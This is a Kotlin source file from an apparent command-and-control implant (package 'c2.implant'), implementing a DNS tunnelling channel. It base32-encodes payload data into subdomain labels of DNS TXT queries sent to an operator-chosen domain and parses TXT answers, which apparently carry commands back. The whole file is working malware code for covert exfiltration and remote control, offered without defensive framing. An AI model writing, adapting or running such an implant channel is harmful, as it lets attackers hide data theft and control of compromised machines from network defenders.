package com.c2.implant.net

import java.io.ByteArrayOutputStream
import java.net.DatagramPacket
import java.net.DatagramSocket
import java.net.InetAddress
import java.util.Random

class DnsChannel(
    private val resolver: String,
    private val domain: String,
    private val psk: ByteArray,
) {
    private val rnd = Random()
    private var seq = 0

    private fun base32(data: ByteArray): String {
        val alphabet = "abcdefghijklmnopqrstuvwxyz234567"
        val sb = StringBuilder()
        var buffer = 0
        var bits = 0
        for (b in data) {
            buffer = (buffer shl 8) or (b.toInt() and 0xff)
            bits += 8
            while (bits >= 5) {
                bits -= 5
                sb.append(alphabet[(buffer shr bits) and 0x1f])
            }
        }
        if (bits > 0) sb.append(alphabet[(buffer shl (5 - bits)) and 0x1f])
        return sb.toString()
    }

    private fun buildQuery(name: String): ByteArray {
        val out = ByteArrayOutputStream()
        val id = rnd.nextInt(0xffff)
        out.write((id shr 8) and 0xff); out.write(id and 0xff)
        out.write(0x01); out.write(0x00)
        out.write(0x00); out.write(0x01)
        out.write(0x00); out.write(0x00)
        out.write(0x00); out.write(0x00)
        out.write(0x00); out.write(0x00)
        for (label in name.split('.')) {
            val b = label.toByteArray(Charsets.US_ASCII)
            out.write(b.size); out.write(b)
        }
        out.write(0)
        out.write(0x00); out.write(0x10)
        out.write(0x00); out.write(0x01)
        return out.toByteArray()
    }

    fun send(payload: ByteArray, timeoutMs: Int = 3000): ByteArray? {
        val s = seq++ and 0xffff
        val tag = String.format("%04x", s)
        val b32 = base32(payload)
        val chunk = b32.take(40)
        val name = "$tag$chunk.$domain"
        val query = buildQuery(name)
        return try {
            val sock = DatagramSocket()
            sock.soTimeout = timeoutMs
            val addr = InetAddress.getByName(resolver)
            sock.send(DatagramPacket(query, query.size, addr, 53))
            val respBuf = ByteArray(4096)
            val resp = DatagramPacket(respBuf, respBuf.size)
            sock.receive(resp)
            sock.close()
            extractTxt(respBuf, resp.length)
        } catch (_: Throwable) { null }
    }

    private fun extractTxt(buf: ByteArray, len: Int): ByteArray? {
        if (len < 12) return null
        var pos = 12
        while (pos < len && buf[pos].toInt() != 0) {
            val l = buf[pos].toInt() and 0xff
            pos += 1 + l
        }
        pos += 5
        if (pos >= len) return null
        val ancount = ((buf[6].toInt() and 0xff) shl 8) or (buf[7].toInt() and 0xff)
        if (ancount <= 0) return null
        if (pos + 2 > len) return null
        pos += 2
        if (pos + 10 > len) return null
        pos += 8
        val rdlen = ((buf[pos].toInt() and 0xff) shl 8) or (buf[pos + 1].toInt() and 0xff)
        pos += 2
        if (pos + rdlen > len) return null
        val out = ByteArrayOutputStream()
        var p = pos
        val end = pos + rdlen
        while (p < end) {
            val l = buf[p].toInt() and 0xff
            p += 1
            if (p + l > end) break
            out.write(buf, p, l)
            p += l
        }
        return out.toByteArray()
    }
}
